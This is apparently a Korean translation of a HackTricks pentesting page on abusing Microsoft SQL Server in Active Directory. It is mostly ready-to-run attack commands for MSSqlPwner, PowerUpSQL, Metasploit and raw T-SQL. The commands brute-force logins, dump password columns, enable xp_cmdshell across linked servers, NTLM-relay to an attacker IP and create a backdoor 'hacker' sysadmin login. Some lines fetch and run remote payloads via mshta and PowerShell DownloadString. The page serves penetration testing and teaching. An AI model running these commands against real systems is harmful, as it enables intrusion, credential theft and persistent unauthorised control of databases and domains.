# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>MSSQL AD 악용

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**MSSQL 열거 / 탐색**

### <span class="translation-source-anchor" id="python"></span>파이썬

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) 도구는 Impacket을 기반으로 합니다. Kerberos 티켓을 사용한 인증과 연결된 서버 체인을 통한 공격을 지원합니다.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>도메인 세션 없이 네트워크에서 열거

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

PowerShell 모듈 [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)은 SQL Server 환경을 위한 탐색, 감사 및 익스플로잇 기능을 제공합니다.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>도메인 세션 없이 네트워크에서 열거

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>도메인 내부에서 열거

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>MSSQL 기본 악용

### <span class="translation-source-anchor" id="access-db"></span>데이터베이스 접근

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### <span class="translation-source-anchor" id="mssql-rce"></span>MSSQL 원격 코드 실행

`xp_cmdshell`을 통해 MSSQL 호스트에서 **명령을 실행**할 수도 있습니다.<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

수동으로 수행하는 방법은 **다음 섹션에서 언급한 페이지를 확인하세요.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>MSSQL 기본 해킹 기법


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>MSSQL 신뢰된 링크

연결된 서버 구성으로 한 MSSQL 인스턴스가 다른 인스턴스를 신뢰하는 경우, 충분한 권한이 있는 사용자는 **이 신뢰 관계를 이용해 다른 인스턴스에서 쿼리를 실행할 수 있습니다**. 이러한 링크를 연쇄적으로 연결하면 사용자가 명령을 실행할 수 있는 잘못 구성된 서버에 도달할 수도 있습니다.<sup>[[3]](#references)</sup>

**데이터베이스 간 연결은 포리스트 트러스트를 통해서도 작동합니다.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>PowerShell 악용

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

사용할 수 있는 또 다른 도구는 [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn)입니다:<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Metasploit을 사용하면 신뢰된 링크를 쉽게 확인할 수 있습니다.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit은 `OPENQUERY()` 함수만 악용하려고 시도합니다. `OPENQUERY()`를 통한 명령 실행에 실패하면 아래 설명된 대로 `EXECUTE` 방식을 **수동으로** 시도해 보세요.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="manual---openquery"></span>수동 - Openquery()

**Linux**에서는 **sqsh**와 **mssqlclient.py.** 를 사용해 MSSQL 콘솔 셸을 얻을 수 있습니다.

**Windows**에서는 링크를 찾아 **MSSQL 클라이언트(예:** [**HeidiSQL**](https://www.heidisql.com))를 사용해 명령을 수동으로 실행할 수도 있습니다.<sup>[[7]](#references)</sup>

_Windows 인증으로 로그인:_

![Metasploit - 수동 - Openquery(): Windows 인증으로 로그인](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="find-trustable-links"></span>신뢰할 수 있는 링크 찾기

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![수동 - Openquery() - 신뢰할 수 있는 링크 찾기: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>신뢰할 수 있는 링크에서 쿼리 실행

링크를 통해 쿼리를 실행합니다(예: 새로 액세스할 수 있게 된 인스턴스에서 추가 링크 찾기):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> 큰따옴표와 작은따옴표가 사용된 위치를 확인하세요. 해당 위치에 맞게 사용하는 것이 중요합니다.

![신뢰할 수 있는 링크 찾기 - 신뢰할 수 있는 링크에서 쿼리 실행: 큰따옴표와 작은따옴표가 사용된 위치를 확인하세요. 해당 위치에 맞게 사용하는 것이 중요합니다](<../../images/image (643).png>)

이러한 신뢰된 링크 체인을 수동으로 계속 따라갈 수 있습니다.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

`OPENQUERY()`를 통해 `exec xp_cmdshell` 같은 작업을 수행할 수 없다면 `EXECUTE` 방식을 사용해 보세요.

### <span class="translation-source-anchor" id="manual---execute"></span>수동 - EXECUTE

`EXECUTE`를 사용해 신뢰된 링크를 악용할 수도 있습니다.

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>로컬 권한 상승

**MSSQL 서비스 계정**에는 흔히 **`SeImpersonatePrivilege`** 사용자 권한이 있으며, 이 권한을 통해 인증 후 클라이언트를 가장할 수 있습니다.

많은 저자가 고안한 전략 중 하나는 공격자가 만든 악성 서비스 또는 중간자 서비스에 SYSTEM 서비스가 인증하도록 강제하는 것입니다. 그러면 이 악성 서비스는 SYSTEM 서비스가 인증을 시도하는 동안 해당 서비스를 가장할 수 있습니다.

[SweetPotato](https://github.com/CCob/SweetPotato)는 이러한 기법 몇 가지를 모아 둔 도구이며 Beacon의 `execute-assembly` 명령으로 실행할 수 있습니다.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>SCCM 관리 지점 NTLM 릴레이(OSD 비밀 정보 추출)
SCCM **관리 지점**의 기본 SQL 역할을 악용해 사이트 데이터베이스에서 네트워크 액세스 계정 및 작업 시퀀스 비밀 정보를 직접 덤프하는 방법을 알아보세요.

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – 연결된 서버(데이터베이스 엔진)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft Learn – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – xp_cmdshell 서버 구성 옵션](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
